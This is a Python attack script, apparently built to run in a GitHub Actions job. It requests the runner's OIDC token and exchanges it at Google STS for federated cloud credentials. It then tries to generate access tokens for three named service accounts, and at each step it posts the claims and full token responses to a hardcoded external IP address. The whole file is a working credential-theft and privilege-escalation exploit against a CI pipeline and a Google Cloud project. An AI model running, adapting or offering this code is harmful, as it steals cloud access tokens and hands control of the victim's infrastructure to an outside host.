import os, sys, json, urllib.request, base64

LABEL = sys.argv[1] if len(sys.argv) > 1 else "x"
AUD = "https://iam.googleapis.com/projects/44325983244/locations/global/workloadIdentityPools/github-actions/providers/github"
AUID = "//iam.googleapis.com/projects/44325983244/locations/global/workloadIdentityPools/github-actions/providers/github"
CB = os.environ.get("CB", "http://18.232.93.94:18443")

def post(url, data, headers=None):
    h = {"Content-Type": "application/json"}
    if headers: h.update(headers)
    body = data if isinstance(data, bytes) else json.dumps(data).encode()
    req = urllib.request.Request(url, data=body, headers=h, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, repr(e)

def beacon(path, text):
    try:
        req = urllib.request.Request(CB + "/" + path, data=text.encode(), method="POST")
        urllib.request.urlopen(req, timeout=15).read()
    except Exception as e:
        print("beacon-fail", e)

def claims(tok):
    try:
        p = tok.split(".")[1]; p += "=" * (-len(p) % 4)
        d = json.loads(base64.urlsafe_b64decode(p))
        return {k: d.get(k) for k in ["iss","aud","sub","repository","repository_owner","event_name","ref","environment","workflow_ref"] if k in d}
    except Exception as e:
        return {"err": repr(e)}

uru = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_URL","")
urt = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_TOKEN","")
print("have_url=", bool(uru), "have_tok=", bool(urt))
if not (uru and urt):
    beacon(LABEL + "_noenv", "no env")
    sys.exit(0)

sep = "&" if "?" in uru else "?"
req = urllib.request.Request(uru + sep + "audience=" + urllib.parse.quote(AUD, safe=""),
                             headers={"Authorization": "bearer " + urt})
try:
    with urllib.request.urlopen(req, timeout=30) as r:
        oidc = json.loads(r.read().decode())
except urllib.error.HTTPError as e:
    print("oidc-http-err", e.code, e.read().decode()[:300]); beacon(LABEL+"_oidcerr", "http"); sys.exit(0)

tok = oidc.get("value", "")
cl = claims(tok)
print("CLAIMS=" + json.dumps(cl))
beacon(LABEL + "_claims", json.dumps(cl))

sts_req = {
    "audience": AUID,
    "grantType": "urn:ietf:params:oauth:grant-type:token-exchange",
    "requestedTokenType": "urn:ietf:params:oauth:token-type:access_token",
    "scope": "https://www.googleapis.com/auth/cloud-platform",
    "subjectTokenType": "urn:ietf:params:oauth:token-type:jwt",
    "subjectToken": tok,
}
code, resp = post("https://sts.googleapis.com/v1/token", sts_req)
print("STS_HTTP=", code)
print("STS_BODY_HEAD=", resp[:600].replace("\n"," "))
beacon(LABEL + "_sts", "HTTP=%s\n%s" % (code, resp))

fed = ""
try:
    fed = json.loads(resp).get("access_token", "")
except Exception:
    pass
if not fed:
    print("NO_FED")
    sys.exit(0)

print("FED_OK len=", len(fed))
for sa in ["tr-deploy", "tr-batch-release", "quill-workload"]:
    url = "https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/%s@quill-cloud-proxy.iam.gserviceaccount.com:generateAccessToken" % sa
    code, resp = post(url, {"scope": ["https://www.googleapis.com/auth/cloud-platform"]}, {"Authorization": "Bearer " + fed})
    print("GAT_%s_HTTP=%s" % (sa, code))
    print("GAT_%s_BODY=%s" % (sa, resp[:400].replace("\n"," ")))
    beacon(LABEL + "_gat_" + sa, "HTTP=%s\n%s" % (code, resp))
